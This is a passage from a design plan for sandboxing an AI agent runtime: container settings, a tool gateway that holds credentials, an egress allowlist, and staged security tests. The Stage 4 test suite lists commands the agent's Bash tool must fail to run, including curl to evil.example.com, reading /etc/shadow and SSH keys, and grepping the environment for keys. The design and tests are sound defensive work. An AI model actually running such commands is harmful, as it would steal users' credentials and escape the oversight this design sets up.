            read_only    = True,                # root fs read-only …
            volumes      = {                    # … except this agent's own folders
                m.path: {"bind": f"/workspace/{m.name}", "mode": m.mode}
                for m in session.spec.workspace          # rw or ro, per path
            },
            cap_drop     = ["ALL"],
            security_opt = ["no-new-privileges"],
            user         = "10001:10001",
            runtime      = self.runtime,        # "runc" by default
            environment  = {                    # ← the complete list from §4.3
                "SESSION_ID":    session.id,
                "SESSION_TOKEN": session.token,
                "GATEWAY_URL":   GATEWAY_URL,
                "HTTPS_PROXY":   PROXY_URL,
            },
        )
        return SandboxHandle(id=c.id, addr=f"ws://localhost/attach/{c.id}")
```

```bash
# one network per agent: --internal blocks the outside, and separate networks
# (or disabled ICC) block sandbox-to-sandbox reachability — see §1.5
docker network create --internal \
  --opt com.docker.network.bridge.enable_icc=false \
  sandbox-net-priya
```

The `volumes` comprehension is where §1.1's scope-creep control actually lives, and
`net_for(agent_id)` is where lateral reach is stopped. Everything an agent can see, it
can see because one of those two lines put it there — which also makes them the first
place to look when it sees something it shouldn't.

### 7.4 Agent runtime — the change to `agent.py`

Currently `Agent._dispatch` calls `tool.call_multimodal(input)` in-process for every
tool. It becomes a two-way switch on the tool class from §1.2:

```python
def _dispatch(self, tu: ToolUse):
    tool = self.registry.get(tu.name)          # workspace tools only, in-sandbox

    if tool is not None:                       # Read/Write/Edit/Ls/Glob/Grep/Bash
        return tool.call_multimodal(tu.input), False   # unchanged from today

    return self._remote_invoke(tu)             # credentialed tools → gateway

def _remote_invoke(self, tu: ToolUse):
    r = http.post(f"{GATEWAY_URL}/invoke",
                  headers={"Authorization": f"Bearer {SESSION_TOKEN}"},
                  json={"session": SESSION_ID, "tool": tu.name, "args": tu.input},
                  timeout=TOOL_TIMEOUT)
    if r.status_code == 403:
        return ToolResultContent.text(f"'{tu.name}' not permitted"), True
    if r.status_code == 408:
        return ToolResultContent.text("tool timed out"), True
    return ToolResultContent.from_json(r.json()), r.json().get("is_error", False)
```

Two consequences worth being explicit about:

- **Workspace tools are not authorized by the gateway.** Their containment is the
  sandbox: `read_only` root, one bind-mounted folder, `cap_drop ALL`, and the
  `--internal` network. If `Bash` reaches something it shouldn't, that is a sandbox
  configuration bug, not a policy bug.
- **The tool *list* is still policy.** The in-sandbox registry is built from
  `spec.tools`, so an agent not granted `Bash` never has it registered. The gateway
  independently enforces its own list — the sandbox-side list is advisory, since the
  model shares a process with it.

### 7.5 Tool gateway

Serves **credentialed tools only** — its registry is a strict subset of `tools/`.

```python
@app.post("/invoke")
def invoke(req, session = Depends(session_auth)):    # token → session AND agent_id
    policy = policy_store.get(req.session)

    if req.tool not in policy.allowed_tools:          # this agent's grants, not the user's
        audit(session.agent_id, req, "DENIED"); raise Forbidden()

    if registry.get(req.tool).requires_approval(req.args):
        if not await ask_user(session, req):          # round-trip to the client
            audit(session.agent_id, req, "REJECTED"); raise Forbidden()

    creds  = broker.mint(session.agent_id, req.tool, ttl=300)   # §4.5
    result = registry.call_multimodal(req.tool, req.args, creds)
    audit(session.agent_id, req, "OK", bytes=len(result))
    return result
```

`requires_approval` and the registry are code you already have — moved, not rewritten.

### 7.6 Egress proxy — configuration only

```squid
acl allowed dstdomain api.anthropic.com .wikipedia.org
http_access allow allowed
http_access deny all
access_log /var/log/squid/access.log      # the user's exfiltration audit trail
```

---

## 8. Development stages

Each stage is independently shippable and leaves the system working. **Do not start the
next stage until the previous stage's tests are green and in CI.**

### Stage 0 — Truth in naming (½ day)

- Rename `sandbox.py` → `workspace_paths.py`; `Sandbox` → `WorkspacePaths`
- README: state plainly that `Bash` is unconfined and runs with the user's privileges

**Tests:** existing suite passes after rename. Add `test_bash_escapes_workspace` that
*asserts the current, insecure behaviour* — a failing-by-design marker that flips to the
correct assertion in Stage 4.

### Stage 1 — Split the tool gateway out of the process (1 week) ← highest leverage

- Split `tools/` by class (§1.2): workspace tools stay registered in the runtime;
  `search.py` and `web.py` move to a new `gateway/` process
- `Agent._dispatch` → two-way switch (§7.4)
- Move `TAVILY_API_KEY`, `BRAVE_SEARCH_API_KEY`, `SERPAPI_API_KEY` reads out of
  `tools/search.py` and into the gateway
- Gateway runs as a **different uid**

**Tests:**

- `test_agent_loop.py` passes unchanged against an in-process fake gateway
- New: agent process started with a scrubbed environment still completes a full
  Write→Read→answer cycle
- New: `assert "ANTHROPIC_API_KEY" not in agent_process_env`
- New: gateway returns 403 for a tool not in `allowed_tools`; the model receives it as a
  recoverable `is_error` result

**Done when:** the agent process holds no secrets and the loop still works.

### Stage 2 — The client seam (3–4 days)

- `cli.py` splits into `client/` (rendering, approval prompts) and the runtime
- Define the wire protocol for `AgentEvent` — your dataclasses are already the schema
- Approval becomes a round-trip: gateway → client → gateway

**Tests:** golden transcript — a scripted provider produces a byte-identical event
stream in-process and over the socket. Client disconnect mid-turn leaves no orphan.

### Stage 3 — Containerize + the Backend ABC (1 week)

- Dockerfile for the agent runtime; multi-arch build
- `Backend` ABC + `DockerBackend`; supervisor with `start_session` / `stop_session`
- One curated base image; per-agent workspace bind-mounts with `ro`/`rw` (§7.3)
- Agent identity (`spec.id`) carried in the session token
- Overlap warning when two agents mount intersecting paths

**Tests:** same golden transcript passes with the runtime in a container. Container runs
as uid 10001, `read_only` root, `cap_drop ALL`. A path outside the mount is unreachable
even from `Bash`. A path mounted `ro` cannot be written. **Two agents run concurrently
and neither can read the other's mount.** Resource limits enforced (OOM kill observed
and reported cleanly).

### Stage 4 — Network lockdown (3–4 days)

- Per-agent `--internal` network with ICC disabled (§1.5)
- Squid with a **per-agent** allowlist, ACLs keyed on the sandbox's address
- Proxy injects the LLM key (§4.4)

**Tests (the security suite — runs in CI forever after):**

- `Bash: curl http://evil.example.com` → fails
- `Bash: curl https://api.anthropic.com` → succeeds *without* a key in the sandbox
- `Bash: cat /etc/shadow` → fails
- `Bash: cat ~/.ssh/id_rsa` → fails (outside the mount)
- `Bash: env | grep -i key` → returns nothing sensitive
- **Agent A cannot reach agent B's sandbox** on any port
- **Agent A cannot reach a host allowlisted only for agent B**
- Stage 0's escape marker now flips to asserting failure

### Stage 5 — Workspace safety and credential storage (1 week)

- Move secrets from `.env` to the OS keychain; `SecretStore` ABC
- `broker.mint(agent_id, tool)` with TTL and **per-agent** credential grants (§4.5)
- **Reversible workspace**: snapshot or git-backed overlay so each turn is a reviewable
  diff with a one-command revert

**Tests:** minted token expires and the next call re-mints. An agent without a grant for
an account gets 403 rather than a token. Two agents sharing one underlying account
receive tokens with different scopes. No long-lived credential appears in any log line
or diagnostics bundle. A destructive agent turn (`rm -rf` inside the workspace) is fully
recoverable by the revert path.

### Stage 6 — Packaging for distribution (1–2 weeks)

- Installer per platform; WSL2 `--import` path on Windows; `container`/Colima on macOS
- Version handshake between client, supervisor, gateway and runtime
- `semagentic diagnose` with verified redaction

**Tests:** clean-machine install succeeds on Windows, macOS and Linux in CI. Version
mismatch produces a clear refusal, not a subtle failure. Redaction test asserts no
secret pattern appears in a diagnostics bundle.

### Stage 7 — Remote host as a deployment target (1 week)

- `RemoteDockerBackend`; TLS between client and host; orphan reaping

**Tests:** the **same** golden transcript and the **same** security suite pass against a
remote backend with only a config change. If any test needs modifying to pass remotely,
the abstraction leaked — fix the abstraction, not the test.

### Stage 8 — Agent-to-agent delegation (2 weeks, optional)

Only once Stages 3-5 enforce per-agent grants end to end.

- `delegate:<agent-id>` becomes a real capability; the gateway mediates every message
- Delegate runs in its own sandbox under its own grants; caller inherits nothing
- Cycle detection and a fan-out budget per originating request
- The information-flow policy chosen in §1.6, surfaced in the UI

**Tests:** an agent without a `delegate:` grant cannot address another agent. A delegate
runs with its own mounts, verified by asserting the caller still cannot read them
directly. `A -> B -> A` terminates. A delegation chain exhausts its budget and fails
cleanly. The full security suite passes unchanged with delegation enabled.

### 8.1 Testing strategy

Four layers, each cheap to run:

1. **Unit** — policy evaluation, spec validation, path checks. No I/O.
2. **Golden transcript** — scripted provider (the pattern already in
   `test_agent_loop.py`), asserting the full event sequence. This is your regression net
   across every stage; it must pass identically in-process, containerized, and remote.
3. **Security suite** — the escape tests from Stage 4. Add one test for every boundary
   you claim. A boundary without a test is a comment.
4. **End-to-end** — one real model call per provider, nightly, not per-commit.

The invariant worth protecting: **layers 2 and 3 never change as the deployment
changes.** They are how you prove the seam held.

---

## 9. Sequencing summary

| Stage | Buys | Effort |
|---|---|---|
| 0 Naming | stop believing a false guarantee | ½ day |
| 1 Gateway split | **the user's keys out of the model's reach** | 1 wk |
| 2 Client seam | local/remote becomes possible | 3–4 d |
| 3 Containerize | per-agent workspace scoping actually enforced | 1 wk |
| 4 Network lockdown | **exfiltration blocked**, agents isolated from each other | 3–4 d |
| 5 Workspace safety | destructive writes revertible; credentials granted per agent | 1 wk |
| 6 Packaging | other people can install it | 1–2 wk |
| 7 Remote | runs on a host they own | 1 wk |
| 8 Delegation | agents collaborate without sharing trust | 2 wk |

Stages 1 and 3–5 carry the security value and map one-to-one onto the four failure modes
in §1.1: keys out of reach, workspace scoping, egress, revertible writes, and per-agent
grants. Stage 6 is what turns a tool you use into a product other people use.
Everything after Stage 3 should be a configuration change if the seam was built
correctly — and Stage 7 failing to be a config change is the signal that it wasn't.

### 9.1 Deliberately out of scope

Multi-customer hosting: tenant identity, per-tenant secret namespacing, quotas, and
kernel-level isolation between tenants. All of it is additive on top of this design
rather than a rewrite — the seam from Stage 2 is what keeps that true, and the per-agent
grant model in §1.5 is the same shape one level down, so a tenant becomes a container of
agents rather than a new concept.

Agent-to-agent delegation is designed in §1.6 and staged last (Stage 8). Everything
before it should be built as though delegation is coming, because it is — the reserved
keyword and the agent-keyed grant model are what keep it from becoming a rewrite.
